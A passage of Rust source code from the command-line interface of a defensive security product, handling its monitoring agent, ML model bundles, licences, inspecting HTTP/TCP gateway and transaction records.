            let summary = securitai_agent_windows::run(engine.clone(), options, |_result| {}).await;

            if json {
                println!("{}", serde_json::to_string_pretty(&summary)?);
            } else {
                println!("\nstopped by  {}", summary.stopped_by);
                println!(
                    "observed    {} file / {} process events ({} duplicates, {} rejected)",
                    summary.file_events,
                    summary.process_events,
                    summary.duplicates,
                    summary.rejected
                );
                println!(
                    "decisions   {} block / {} hold / {} allow",
                    summary.blocked, summary.held, summary.allowed
                );
                if summary.contained > 0 || summary.contained_dry_run > 0 {
                    println!(
                        "containment {} copied / {} dry run / {} error",
                        summary.contained, summary.contained_dry_run, summary.containment_errors
                    );
                }
                if summary.repeat_contained > 0 {
                    println!("repeat watch  {} copied", summary.repeat_contained);
                }
                if summary.expired > 0 {
                    println!("ttl release   {} restored", summary.expired);
                }
                if let Some(error) = &summary.watcher_error {
                    println!("watcher     {error}");
                }
                if let Some(error) = &summary.process_error {
                    println!("processes   {error}");
                }
            }
            Ok(EXIT_OK)
        }
        AgentCommand::Service { command } => handle_agent_service(db, command, json),
    }
}

fn handle_agent_service(
    db: Option<&Path>,
    command: AgentServiceCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    #[cfg(target_os = "macos")]
    {
        let engine = open_engine(db)?;
        match command {
            AgentServiceCommand::Install { watch } => {
                let binary = std::env::current_exe()?;
                let plist = securitai_agent_macos::service::install(
                    &binary,
                    &engine.config().database_path,
                    &watch,
                )?;
                if json {
                    println!(
                        "{}",
                        serde_json::json!({
                            "plist": plist.display().to_string(),
                            "loaded": false,
                            "start_command": securitai_agent_macos::service::load_command(&plist),
                        })
                    );
                } else {
                    println!("wrote {}", plist.display());
                    println!("validated with plutil -lint");
                    println!(
                        "watching       {}",
                        if watch.is_empty() {
                            "default user folders".to_string()
                        } else {
                            watch
                                .iter()
                                .map(|path| path.display().to_string())
                                .collect::<Vec<_>>()
                                .join(", ")
                        }
                    );
                    println!(
                        "start it with  {}",
                        securitai_agent_macos::service::load_command(&plist)
                    );
                    println!(
                        "stop it with   {}",
                        securitai_agent_macos::service::unload_command()
                    );
                    println!("note: the plist was written but NOT loaded; starting a background");
                    println!("      agent is your decision, and it runs in observe mode");
                }
                Ok(EXIT_OK)
            }
            AgentServiceCommand::Uninstall => {
                let removed = securitai_agent_macos::service::uninstall()?;
                if json {
                    println!("{}", serde_json::json!({ "removed": removed }));
                } else if removed {
                    println!("removed the LaunchAgent plist");
                    println!(
                        "if it is running, stop it with {}",
                        securitai_agent_macos::service::unload_command()
                    );
                } else {
                    println!("no LaunchAgent plist installed");
                }
                Ok(EXIT_OK)
            }
            AgentServiceCommand::Status => {
                let installed = securitai_agent_macos::service::is_installed();
                let plist = securitai_agent_macos::service::plist_path()?;
                if json {
                    println!(
                        "{}",
                        serde_json::json!({
                            "installed": installed,
                            "plist": plist.display().to_string(),
                            "label": securitai_agent_macos::service::LABEL,
                        })
                    );
                } else {
                    println!("label            {}", securitai_agent_macos::service::LABEL);
                    println!("plist            {}", plist.display());
                    println!("installed        {}", if installed { "yes" } else { "no" });
                    println!("mode             observe only (no OS enforcement)");
                }
                Ok(EXIT_OK)
            }
        }
    }
    #[cfg(not(target_os = "macos"))]
    {
        let _ = (db, command);
        not_implemented(
            "agent service",
            9,
            "LaunchAgent installation is macOS-only; run the agent in the foreground on this platform",
            0,
            json,
        )
    }
}

fn handle_model(
    db: Option<&Path>,
    command: ModelCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        ModelCommand::Activate {
            bundle,
            slot,
            dry_run,
        } => ops::handle_model_activate(db, &bundle, &slot, dry_run, json),
        ModelCommand::Rollback => ops::handle_model_rollback(db, json),
        other => handle_model_bundle(other, json),
    }
}

fn handle_model_bundle(
    command: ModelCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let dir = securitai_ai::default_bundle_dir();
    let bundle = match securitai_ai::Bundle::load(&dir) {
        Ok(bundle) => bundle,
        Err(error) => {
            if json {
                println!(
                    "{}",
                    serde_json::json!({
                        "status": "unavailable",
                        "path": dir.display().to_string(),
                        "error": error.to_string(),
                        "build": "scripts/export_models.py",
                        "env": securitai_ai::MODELS_ENV,
                        "gate": "AI analysis also requires a licence that allows it",
                    })
                );
            } else {
                println!("model bundle    not available");
                println!("looked in       {}", dir.display());
                println!("reason          {error}");
                println!("build it with   .venv-models/bin/python scripts/export_models.py");
                println!(
                    "then point at it with  --models <dir>  or  {}=<dir>",
                    securitai_ai::MODELS_ENV
                );
            }
            return Ok(EXIT_ERROR);
        }
    };

    match command {
        ModelCommand::Status => {
            let summary = securitai_ai::StaticModelAnalyzer::from_bundle(bundle).summary();
            if json {
                println!("{}", serde_json::to_string_pretty(&summary)?);
            } else {
                println!(
                    "model            {} ({})",
                    summary.model_version, summary.path
                );
                println!(
                    "trained at       {}",
                    summary.trained_at.as_deref().unwrap_or("unknown")
                );
                println!(
                    "sklearn          {}",
                    summary.sklearn_version.as_deref().unwrap_or("unknown")
                );
                println!(
                    "features         {} ({} tf-idf terms, {} classes)",
                    summary.features, summary.text_terms, summary.classes
                );
                println!("reliability      {:.2}", summary.reliability);
                println!(
                    "analyser         {} (HTTP request events only)",
                    securitai_ai::ANALYZER_ID
                );
                println!();
                for (name, status) in &summary.artifacts {
                    println!("  {name:<20} {status}");
                }
                println!();
                println!(                    "gate             a Premium engine loads this bundle automatically; --no-ai opts out"
                );
                println!(
                    "                 set {} or pass --models to override the location",
                    securitai_ai::MODELS_ENV
                );
            }
            Ok(EXIT_OK)
        }
        ModelCommand::Score { event } => {
            let analyzer = securitai_ai::StaticModelAnalyzer::from_bundle(bundle);
            let raw = std::fs::read_to_string(&event)?;
            let parsed: serde_json::Value = serde_json::from_str(&raw).map_err(|error| {
                boxed_error(format!("invalid JSON in {}: {error}", event.display()))
            })?;
            let value = parsed.get("event").cloned().unwrap_or(parsed);
            let event: SecurityEvent = serde_json::from_value(value)
                .map_err(|error| boxed_error(format!("not a security event: {error}")))?;
            securitai_core::validate_event(&event)?;
            let score = analyzer.score_event(&event);
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "analyzer": securitai_ai::ANALYZER_ID,
                        "model_version": analyzer.bundle().model_version(),
                        "predicted": score.label,
                        "predicted_index": score.predicted,
                        "risk_score": score.risk_score,
                        "confidence": score.confidence,
                        "normal_probability": score.normal_probability,
                        "probabilities": score.probabilities,
                    }))?
                );
            } else {
                println!(
                    "model            {} ({})",
                    analyzer.bundle().model_version(),
                    securitai_ai::ANALYZER_ID
                );
                println!("event type       {:?}", event.event_type);
                println!("predicted        {}", score.label);
                println!(
                    "risk score       {:.1}  (100 x (1 - P(normal)))",
                    score.risk_score
                );
                println!("confidence       {:.3}", score.confidence);
                println!("normal prob      {:.4}", score.normal_probability);
                let mut ranked = score.probabilities.clone();
                ranked.sort_by(|a, b| {
                    b.probability
                        .partial_cmp(&a.probability)
                        .unwrap_or(std::cmp::Ordering::Equal)
                });
                println!("top classes");
                for entry in ranked.iter().take(3) {
                    println!("  {:<32} {:.4}", entry.label, entry.probability);
                }
            }
            Ok(EXIT_OK)
        }
        ModelCommand::Activate { .. } | ModelCommand::Rollback => {
            unreachable!("activate and rollback are handled before loading the bundle")
        }
        ModelCommand::Verify => {
            let report = bundle.verify_parity()?;
            let pass = report.is_pass();
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "passed": pass,
                        "rows": report.rows,
                        "predicted_matches": report.predicted_matches,
                        "max_probability_deviation": report.max_probability_deviation,
                        "preprocessed_matches": report.preprocessed_matches,
                        "max_preprocessed_deviation": report.max_preprocessed_deviation,
                    }))?
                );
            } else {
                println!("reference rows   {}", report.rows);
                println!(
                    "predictions      {}/{} match sklearn",
                    report.predicted_matches, report.rows
                );
                println!(
                    "probabilities    max deviation {:.3e} (limit 1e-6)",
                    report.max_probability_deviation
                );
                println!(
                    "feature vector   {}",
                    if report.preprocessed_matches {
                        "identical indices"
                    } else {
                        "indices differ"
                    }
                );
                println!(
                    "                 max deviation {:.3e} (limit 1e-9)",
                    report.max_preprocessed_deviation
                );
                println!(
                    "result           {}",
                    if pass { "PARITY OK" } else { "PARITY FAILED" }
                );
            }
            Ok(if pass { EXIT_OK } else { EXIT_ERROR })
        }
    }
}

fn handle_license(
    db: Option<&Path>,
    command: LicenseCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        LicenseCommand::Status => {
            let engine = open_engine(db)?;
            let state = engine.license_state();
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "tier": engine.entitlement().tier(),
                        "premium": engine.entitlement().has_premium(),
                        "ai_analysis": engine.entitlement().allows_ai_analysis(),
                        "advanced_policy": engine.entitlement().allows_advanced_policy(),
                        "state": state,
                        "development_signing_key": securitai_licensing::uses_development_key(),
                        "public_key": securitai_licensing::active_public_key_hex(),
                    }))?
                );
            } else {
                println!("tier             {}", engine.entitlement().tier());
                println!("state            {}", state.summary());
                println!(
                    "premium          {}",
                    if engine.entitlement().has_premium() {
                        "yes"
                    } else {
                        "no"
                    }
                );
                println!(
                    "signing key      {}",
                    if securitai_licensing::uses_development_key() {
                        "development key (test only; set SECURITAI_LICENSE_PUBKEY for a release)"
                    } else {
                        "build key"
                    }
                );
                println!(
                    "note             local AI loads automatically on every tier; --no-ai opts out, and Premium adds advanced policy controls"
                );
            }
            Ok(EXIT_OK)
        }
        LicenseCommand::Activate { file } => {
            let raw = std::fs::read_to_string(&file)?;
            let signed: securitai_licensing::SignedLicense = serde_json::from_str(&raw)?;
            let payload = securitai_licensing::authority::verify(
                &signed,
                &securitai_licensing::active_public_key_hex(),
            )?;
            let engine = open_engine(db)?;
            engine.storage().save_license_cache(&LicenseCacheEntry {
                license_id: payload.license_id.clone(),
                user_id: Some(payload.user_id.clone()),
                tier: payload.tier.as_str().to_string(),
                status: "active".to_string(),
                issued_at: payload.issued_at,
                expires_at: payload.expires_at,
                offline_grace_ends_at: if payload.expires_at == i64::MAX {
                    None
                } else {
                    Some(
                        payload
                            .expires_at
                            .saturating_add(securitai_licensing::DEFAULT_OFFLINE_GRACE_MS),
                    )
                },
                payload_json: Some(serde_json::to_string(&payload)?),
                signature: Some(signed.signature.clone()),
            })?;
            engine.storage().append_audit(
                "cli",
                "license.activate",
                Some(&payload.license_id),
                "success",
                Some(&format!(
                    "tier={}; expires_at={}; device={}",
                    payload.tier.as_str(),
                    payload.expires_at,
                    payload.device_id.as_deref().unwrap_or("unbound")
                )),
            )?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({
                        "license_id": payload.license_id,
                        "tier": payload.tier.as_str(),
                        "expires_at": payload.expires_at,
                    })
                );
            } else {
                println!(
                    "activated {} ({}) until {}",
                    payload.license_id,
                    payload.tier.as_str(),
                    if payload.expires_at == i64::MAX {
                        "never".to_string()
                    } else {
                        time::format_rfc3339_millis(payload.expires_at)
                    }
                );
                println!("restart a running agent or proxy for the new tier to apply");
            }
            Ok(EXIT_OK)
        }
        LicenseCommand::Deactivate => {
            let engine = open_engine(db)?;
            engine.storage().clear_license_cache()?;
            engine
                .storage()
                .append_audit("cli", "license.deactivate", None, "success", None)?;
            if json {
                println!("{}", serde_json::json!({ "tier": "free" }));
            } else {
                println!("licence removed; this installation is back on the Free tier");
            }
            Ok(EXIT_OK)
        }
        LicenseCommand::Issue {
            user,
            days,
            device,
            out,
            dev_key,
        } => {
            if !dev_key {
                return Err(boxed_error(
                    "refusing to sign with the development key; pass --dev-key to confirm this licence is for testing only",
                ));
            }
            let expires_at = if days <= 0 {
                i64::MAX
            } else {
                time::now_millis().saturating_add(days.saturating_mul(86_400_000))
            };
            let license_id = format!("dev-{}", time::now_millis());
            let signed = securitai_licensing::state::issue_development_license(
                &license_id,
                &user,
                device,
                expires_at,
            );
            std::fs::write(&out, serde_json::to_string_pretty(&signed)?)?;
            if json {
                println!(
                    "{}",
                    serde_json::json!({ "license_id": license_id, "path": out.display().to_string() })
                );
            } else {
                println!(
                    "wrote development licence {license_id} to {}",
                    out.display()
                );
                println!(
                    "public key       {}",
                    securitai_licensing::active_public_key_hex()
                );
                println!("warning: anyone with this build can mint a licence; do not ship the development key");
            }
            Ok(EXIT_OK)
        }
    }
}

fn throttle_config_from(
    args: &ThrottleArgs,
) -> Result<Option<ThrottleConfig>, Box<dyn std::error::Error>> {
    if args.no_throttle {
        return Ok(None);
    }
    let mode = Mode::parse(&args.throttle_mode).map_err(boxed_error)?;
    let scope = Scope::parse(&args.scope).map_err(boxed_error)?;
    let tcp_unit = TcpUnit::parse(&args.tcp_unit).map_err(boxed_error)?;
    let exempt = args
        .exempt
        .iter()
        .map(|value| Cidr::parse(value).map_err(boxed_error))
        .collect::<Result<Vec<_>, _>>()?;
    let trusted_proxies = args
        .trusted_proxies
        .iter()
        .map(|value| Cidr::parse(value).map_err(boxed_error))
        .collect::<Result<Vec<_>, _>>()?;
    let config = ThrottleConfig {
        mode,
        window_ms: (args.window_seconds.max(1) as i64) * 1_000,
        allow_and_log_limit: args.allow_and_log,
        base_ban_ms: (args.ban_seconds.max(1) as i64) * 1_000,
        max_ban_ms: (args.max_ban_seconds.max(args.ban_seconds).max(1) as i64) * 1_000,
        strike_decay_ms: 86_400_000,
        score_per_request: args.score_per_request,
        score_threshold: args.score_threshold,
        score_half_life_ms: (args.score_half_life_seconds.max(1) as i64) * 1_000,
        tarpit_ms: args.tarpit_ms.min(60_000) as i64,
        tcp_unit,
        scope,
        subnet_prefix: args.subnet_prefix,
        exempt,
        trusted_proxies,
        dry_run: args.dry_run,
        max_clients: 4_096,
    };
    config.validate().map_err(boxed_error)?;
    Ok(Some(config))
}

fn describe_throttle(config: &ThrottleConfig) -> String {
    let mut text = format!(
        "{} allow_and_log/{}s per client; ban {}s..{}s; scope {}; mode {}",
        config.allow_and_log_limit,
        config.window_ms / 1_000,
        config.base_ban_ms / 1_000,
        config.max_ban_ms / 1_000,
        config.scope.as_str(),
        config.mode.as_str(),
    );
    if config.mode == Mode::Score {
        text.push_str(&format!(
            "; score {:.1}/{:.1} per request, half-life {}s",
            config.score_per_request,
            config.score_threshold,
            config.score_half_life_ms / 1_000
        ));
    }
    if config.tarpit_ms > 0 {
        text.push_str(&format!("; tarpit {}ms", config.tarpit_ms));
    }
    if !config.trusted_proxies.is_empty() {
        text.push_str(&format!(
            "; trusted proxies {}",
            config.trusted_proxies.len()
        ));
    }
    if config.dry_run {
        text.push_str("; dry-run");
    }
    text
}

async fn handle_tcp(
    db: Option<&Path>,
    command: TcpCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        TcpCommand::Run {
            listen,
            upstream,
            observe,
            smb,
            throttle,
            duration,
        } => {
            let engine = Arc::new(open_engine(db)?);
            let mut config = TcpProxyConfig::new(listen, upstream);
            if observe {
                config = config.observe();
            }
            if smb {
                config = config.with_smb();
            }
            let mut throttle = throttle_config_from(&throttle)?;
            if observe {
                if let Some(config) = throttle.as_mut() {
                    config.dry_run = true;
                }
            }
            let throttle_summary = throttle.as_ref().map(describe_throttle);
            if let Some(throttle) = throttle {
                config = config.with_throttle(throttle);
            }
            let ai_label = if engine.ai_active() {
                "rules + TCP semantic AI"
            } else {
                "rules"
            };
            let proxy = Arc::new(TcpProxy::new(engine, config));
            let handle = proxy.bind().await?;
            if !json {
                println!(
                    "TCP gateway listening on {} -> {} ({})",
                    handle.local_addr,
                    upstream,
                    if observe { "observe" } else { "enforce" }
                );
                println!("plaintext payload inspection ({ai_label}); BLOCK closes the flow");
                if smb {
                    println!(
                        "SMB mode: SMB1/SMB2 framing + share/path/access/IOCTL/NTLMSSP metadata; \
SMB3 encrypted or compressed frames are opaque"
                    );
                }
                match &throttle_summary {
                    Some(summary) => println!("throttle      {summary}"),
                    None => println!("throttle      off"),
                }
            }
            if duration == 0 {
                std::future::pending::<()>().await;
            } else {
                tokio::time::sleep(Duration::from_secs(duration)).await;
            }
            let stats = handle.stats();
            handle.shutdown().await;
            if json {
                println!("{}", serde_json::to_string_pretty(&stats)?);
            } else {
                println!(
                    "connections {}  blocked {}  held {}  throttled {}  forwarded bytes {}  errors {}",
                    stats.connections,
                    stats.blocked,
                    stats.held,
                    stats.throttled,
                    stats.bytes_forwarded,
                    stats.errors
                );
                if stats.throttle_bans > 0 || stats.would_throttle > 0 {
                    println!(
                        "throttle bans {}  would-throttle {}",
                        stats.throttle_bans, stats.would_throttle
                    );
                }
                if smb {
                    println!(
                        "smb frames {} ({} request / {} response)  opaque {}  parse errors {}",
                        stats.smb_frames,
                        stats.smb_requests,
                        stats.smb_responses,
                        stats.smb_opaque,
                        stats.smb_errors
                    );
                }
            }
            Ok(EXIT_OK)
        }
    }
}

async fn handle_proxy(
    db: Option<&Path>,
    command: ProxyCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    match command {
        ProxyCommand::Run {
            listen,
            mode,
            upstream,
            observe,
            hold_downloads,
            hold_max_mb,
            adaptive_hold,
            throttle,
            mitm_hosts,
            ca_dir,
            dev_tier,
            app_source,
            app_source_port,
            no_app_source,
            shadow_patch,
            shadow_scope,
            shadow_client,
            serve_canary,
            rotate_canary_salt,
            duration,
        } => {
            let mut config = match mode.as_str() {
                "forward" => ProxyConfig::forward(listen),
                "reverse" => {
                    let upstream = upstream.ok_or("--mode reverse needs --upstream")?;
                    ProxyConfig::new(listen, upstream)
                }
                other => return Err(format!("unknown mode '{other}'").into()),
            };
            if observe {
                config = config.observe();
            }
            config = config
                .hold_downloads(hold_downloads)
                .hold_max_bytes((hold_max_mb as usize).saturating_mul(1024 * 1024));
            if !mitm_hosts.is_empty() {
                config = config.mitm(mitm_hosts);
            }
            if let Some(dir) = ca_dir {
                config = config.with_ca_dir(dir);
            }
            if let Some(prefix) = shadow_scope.clone() {
                config = config.shadow_scope_path(Some(prefix));
            }
            if let Some(client) = shadow_client.as_deref() {
                let parsed: std::net::IpAddr = client
                    .parse()
                    .map_err(|_| boxed_error(format!("invalid --shadow-client IP '{client}'")))?;
                config = config.shadow_scope_client(Some(parsed));
            }
            config = config.serve_canaries(serve_canary);
            let mut throttle = throttle_config_from(&throttle)?;
            if observe {
                if let Some(config) = throttle.as_mut() {
                    config.dry_run = true;
                }
            }
            let throttle_summary = throttle.as_ref().map(describe_throttle);
            config.throttle = throttle;
            let entitlement: Option<Arc<dyn securitai_policy::Entitlement>> =
                match dev_tier.as_deref() {
                    Some("premium") => {
                        eprintln!(
                        "securitai: development tier override (premium) — no licence was verified"
                    );
                        Some(Arc::new(securitai_policy::StaticEntitlement::premium()))
                    }
                    Some("free") | None => None,
                    Some(other) => return Err(format!("unknown --dev-tier '{other}'").into()),
                };
            let engine = Arc::new(open_engine_with(db, entitlement, adaptive_hold)?);
            if let Some(path) = shadow_patch.as_deref() {
                let rule = parse_patch_rule(path)?;
                let report = engine.set_shadow_patch(&rule)?;
                if !json {
                    println!(
                        "shadow patch   {} ({}) evaluating only; live decisions are unchanged",
                        report.rule_ids.join(","),
                        rule.name
                    );
                }
            }
            // Fail closed at start-up. A Premium gateway must not silently
            // degrade to rules-only, and a configured bundle that cannot be
            // verified must not be ignored. `--no-ai` is the explicit opt-out.
            if !engine.config().no_ai {
                if let Some(bundle) = engine.config().nexus_bundle.as_ref() {
                    if engine.nexus_state().is_none() {
                        return Err(format!(
                            "the configured model bundle at {} failed verification or could not be loaded; refusing to start (use --no-ai to run rule-only)",
                            bundle.display()
                        )
                        .into());
                    }
                }
                if engine.entitlement().allows_ai_analysis() && !engine.ai_active() {
                    return Err(
                        "Premium AI is enabled but no usable model bundle was found; refusing to start (use --no-ai to run rule-only)"
                            .into(),
                    );
                }
            }
            // Local source context: explicit path wins; otherwise a reverse
            // proxy on a loopback upstream asks the listener on that port.
            let upstream_addr = config.upstream;
            let mut source_summary: Option<String> = None;
            let mut source_note: Option<String> = None;
            if no_app_source {
                source_note = Some("off (--no-app-source)".to_string());
            } else if let Some(path) = app_source.as_ref() {
                let mut context = securitai_runtime::SourceContext::analyze(path)?;
                if rotate_canary_salt {
                    context.rotate_canary_salt();
                }
                source_summary = Some(context.summary());
                engine.enable_source_context(context)?;
            } else if mode == "reverse" {
                let port = app_source_port.or_else(|| upstream_addr.map(|addr| addr.port()));
                let local_upstream = upstream_addr
                    .map(|addr| addr.ip().is_loopback())
                    .unwrap_or(false);
                if let Some(port) = port.filter(|_| local_upstream || app_source_port.is_some()) {
                    match securitai_runtime::SourceContext::from_listener_port(port) {
                        Ok(mut context) => {
                            if rotate_canary_salt {
                                context.rotate_canary_salt();
                            }
                            source_summary = Some(context.summary());
                            engine.enable_source_context(context)?;
                        }
                        Err(error) => {
                            source_note = Some(format!("not available ({error})"));
                        }
                    }
                } else {
                    source_note = Some(
                        "off (non-loopback upstream; pass --app-source <path> or --app-source-port <port>)"
                            .to_string(),
                    );
                }
            } else {
                source_note = Some("off (pass --app-source <path> for forward mode)".to_string());
            }
            let ai_summary = engine.ai_summary();
            let nexus_summary = engine.nexus_state().map(|state| state.summary());
            let proxy = Arc::new(Proxy::new(engine, config));
            let ca = proxy.ca_path();
            let handle = proxy.bind().await?;
            if !json {
                println!(
                    "gateway listening on http://{} ({mode} mode{})",
                    handle.local_addr,
                    if observe { ", observe" } else { ", enforce" }
                );
                println!(
                    "request and response are both inspected; BLOCK answers 403, HOLD is forwarded and recorded"
                );
                println!("AI analysis  {ai_summary}");
                if let Some(summary) = &source_summary {
                    println!("source context  {summary} (local only, read-only)");
                } else if let Some(note) = &source_note {
                    println!("source context  {note}");
                }
                if hold_downloads {
                    println!(
                        "downloads    complete fleet-blocked downloads up to {hold_max_mb} MiB are held in the vault"
                    );
                } else {
                    println!("downloads    not held (use --hold-downloads)");
                }
                if adaptive_hold {
                    println!("adaptive     on (beta: repeated holds per client escalate to block)");
                }
                match &throttle_summary {
                    Some(summary) => println!("throttle      {summary}"),
                    None => println!("throttle      off"),
                }
                if let Some(nexus) = nexus_summary {
                    println!("NEXUS         {nexus}");
                }
                match &ca {
                    Some(path) => println!(
                        "HTTPS inspection CA: {} (trust it explicitly; it is never installed for you)",
                        path.display()
                    ),
                    None => println!(
                        "HTTPS is tunnelled without inspection (no --mitm-host configured)"
                    ),
                }
            }
            if duration == 0 {
                std::future::pending::<()>().await;
            } else {
                tokio::time::sleep(Duration::from_secs(duration)).await;
            }
            let stats = handle.stats();
            handle.shutdown().await;
            if json {
                println!("{}", serde_json::to_string_pretty(&stats)?);
            } else {
                println!(
                    "requests {}  forwarded {}  blocked {}  held {}  throttled {}  rejected {}  upstream_errors {}",
                    stats.requests,
                    stats.forwarded,
                    stats.blocked,
                    stats.held,
                    stats.throttled,
                    stats.rejected,
                    stats.upstream_errors
                );
                if stats.throttle_bans > 0 || stats.would_throttle > 0 {
                    println!(
                        "throttle bans {}  would-throttle {}",
                        stats.throttle_bans, stats.would_throttle
                    );
                }
                println!(
                    "responses inspected {}  responses blocked {}  tunnels {}  tls_failures {}",
                    stats.responses_inspected,
                    stats.responses_blocked,
                    stats.tunnels,
                    stats.tls_failures
                );
                if stats.downloads_held > 0 || stats.downloads_would_hold > 0 {
                    println!(
                        "downloads held {}  would-hold {}",
                        stats.downloads_held, stats.downloads_would_hold
                    );
                }
                if stats.canaries_served > 0 || stats.restricted > 0 {
                    println!(
                        "canaries served {}  restricted-survival {}",
                        stats.canaries_served, stats.restricted
                    );
                }
            }
            Ok(EXIT_OK)
        }
        ProxyCommand::Ca { ca_dir } => {
            let dir = ca_dir.unwrap_or_else(|| {
                let mut path = EngineConfig::resolve_default().data_dir;
                path.push("ca");
                path
            });
            let ca = securitai_proxy::tls::CertificateAuthority::load_or_create(&dir)
                .map_err(|error| error.to_string())?;
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "ca_certificate": ca.ca_path().display().to_string(),
                        "trusted": false,
                    }))?
                );
            } else {
                println!("inspection CA certificate: {}", ca.ca_path().display());
                println!("it is NOT in the system trust store; add it yourself to decrypt HTTPS:");
                println!(
                    "  security add-trusted-cert -d -r trustRoot -k ~/Library/Keychains/login.keychain-db {}",
                    ca.ca_path().display()
                );
            }
            Ok(EXIT_OK)
        }
    }
}

fn handle_transactions(
    db: Option<&Path>,
    command: TransactionsCommand,
    json: bool,
) -> Result<u8, Box<dyn std::error::Error>> {
    let engine = open_engine(db)?;
    let storage = engine.storage();
    match command {
        TransactionsCommand::List {
            limit,
            host,
            status,
            decision,
        } => {
            let filter = securitai_storage::TransactionFilter {
                host,
                status,
                decision,
            };
            let rows = storage.list_transactions(limit, &filter)?;
            if json {
                println!("{}", serde_json::to_string_pretty(&rows)?);
            } else {
                println!(
                    "{:<36}  {:<19}  {:<7}  {:<7}  {:<6}  {:<6}  {}",
                    "TRANSACTION", "STARTED", "REQ", "RESP", "RISK", "STATUS", "DESTINATION"
                );
                for row in &rows {
                    let started = chrono_like(row.started_at);
                    println!(
                        "{:<36}  {:<19}  {:<7}  {:<7}  {:>6.1}  {:<6}  {}:{}",
                        row.transaction_id,
                        started,
                        row.request_decision
                            .as_ref()
                            .map(|decision| decision.as_str())
                            .unwrap_or("-"),
                        row.response_decision
                            .as_ref()
                            .map(|decision| decision.as_str())
                            .unwrap_or("-"),
                        row.request_risk.unwrap_or(0.0),
                        row.status,
                        row.host,
                        row.port
                    );
                }
                println!("{} transaction(s)", rows.len());
            }
            Ok(EXIT_OK)
        }
        TransactionsCommand::Show { id } => {
            let transaction = storage
                .transaction(&id)?
                .ok_or_else(|| format!("no transaction '{id}'"))?;
            let messages = storage.transaction_messages(&id)?;
            let inferences = storage.transaction_inferences(&id)?;
            let bodies: Vec<(String, String)> = ["request", "response"]
                .iter()
                .filter_map(|direction| {
                    storage
                        .load_transaction_body(&id, direction)
                        .ok()
                        .flatten()
                        .map(|body| {
                            let preview =
                                String::from_utf8_lossy(&body[..body.len().min(2048)]).into_owned();
                            (direction.to_string(), preview)
                        })
                })
                .collect();
            if json {
                println!(
                    "{}",
                    serde_json::to_string_pretty(&serde_json::json!({
                        "transaction": transaction,
                        "messages": messages,
                        "inferences": inferences,
                        "bodies": bodies.iter().cloned().collect::<std::collections::BTreeMap<_, _>>(),
                    }))?
                );
            } else {
                println!(
                    "{}  {}:{}\n  {} / {}  status {}  latency {}ms",
                    transaction.transaction_id,
                    transaction.host,
                    transaction.port,
                    transaction.mode,
                    transaction.tls_mode,
                    transaction.status,
                    transaction.latency_ms.unwrap_or(0)
                );
                println!(
                    "  request  decision {}  risk {:.1}",
                    transaction
                        .request_decision
                        .as_ref()
                        .map(|decision| decision.as_str())
                        .unwrap_or("-"),
                    transaction.request_risk.unwrap_or(0.0)
                );
                println!(
                    "  response decision {}  risk {:.1}",
                    transaction
                        .response_decision
                        .as_ref()
                        .map(|decision| decision.as_str())
                        .unwrap_or("-"),
                    transaction.response_risk.unwrap_or(0.0)
                );
                for message in &messages {
                    println!(
                        "  [{}] {}  body {} bytes sha256 {}",
                        message.direction,
                        message.head_line,
                        message.body_size,
                        message.body_sha256.as_deref().unwrap_or("-")
                    );
                }
                for inference in &inferences {
                    println!(
                        "  model {:<28} {:<10} label {:<10} risk {:>5.1} ood {} applicable {} {}us{}",
                        inference.model_id,
                        inference.direction,
                        inference.label.as_deref().unwrap_or("-"),
                        inference.risk_score.unwrap_or(0.0),
                        if inference.ood { "yes" } else { "no" },
                        if inference.applicable { "yes" } else { "no" },
                        inference.processing_us.unwrap_or(0),
                        inference
                            .error
                            .as_ref()
                            .map(|error| format!("  error: {error}"))
                            .unwrap_or_default()
                    );
                }
                for (direction, body) in &bodies {
                    println!("  {direction} body:\n{body}");
                }
            }
            Ok(EXIT_OK)
        }
    }
}

fn handle_nexus(command: NexusCommand, json: bool) -> Result<u8, Box<dyn std::error::Error>> {
    let (bundle, verify) = match command {
        NexusCommand::Status { bundle } => (bundle, false),
        NexusCommand::Verify { bundle } => (bundle, true),
    };
    let dir = bundle
        .or_else(|| EngineConfig::resolve_default().nexus_bundle)
        .or_else(securitai_nexus::default_bundle_dir)
        .ok_or_else(|| "no NEXUS bundle found; set SECURITAI_NEXUS_BUNDLE".to_string())?;
    let runner = securitai_nexus::Runner::load(&dir).map_err(|error| error.to_string())?;
    let mut report = securitai_nexus::availability_report(&runner);

    if verify {
        let mut runs = Vec::new();
        for id in runner.model_ids() {
            if !runner.is_available(&id) {
                continue;
            }
            let Some(feeds) = neutral_feeds(&id) else {
                continue;
            };
            let started = std::time::Instant::now();
            let result = runner.infer(&id, &feeds);
            let elapsed = started.elapsed().as_micros() as u64;
            runs.push(match result {
                Ok(output) => serde_json::json!({
                    "model_id": id,
                    "ok": true,
                    "label": output.label,
                    "risk": output.positive_probability,
                    "latency_us": output.elapsed_us,
                }),
                Err(error) => serde_json::json!({
                    "model_id": id,
                    "ok": false,
                    "error": error.to_string(),
                    "latency_us": elapsed,
                }),
            });
        }
        report["runs"] = serde_json::Value::Array(runs);
    }

    if json {
        println!("{}", serde_json::to_string_pretty(&report)?);
        return Ok(EXIT_OK);
    }

    println!("bundle: {}", dir.display());
    println!(
        "{} of {} models executable, {} unavailable",
        report["executable"], report["bundle"]["models"], report["unavailable"]
    );
    for model in report["models"].as_array().cloned().unwrap_or_default() {
        println!(
            "  {:<28} {:<18} {:<9} {}{}",
            model["model_id"].as_str().unwrap_or("?"),
            model["role"].as_str().unwrap_or("-"),
            if model["available"].as_bool().unwrap_or(false) {
                "available"
            } else {
                "unavailable"
            },
            model["max_recommendation"].as_str().unwrap_or("-"),
            model["unavailable_reason"]
                .as_str()
                .map(|reason| format!("  ({reason})"))
                .unwrap_or_default()
        );
    }
    if let Some(runs) = report["runs"].as_array() {
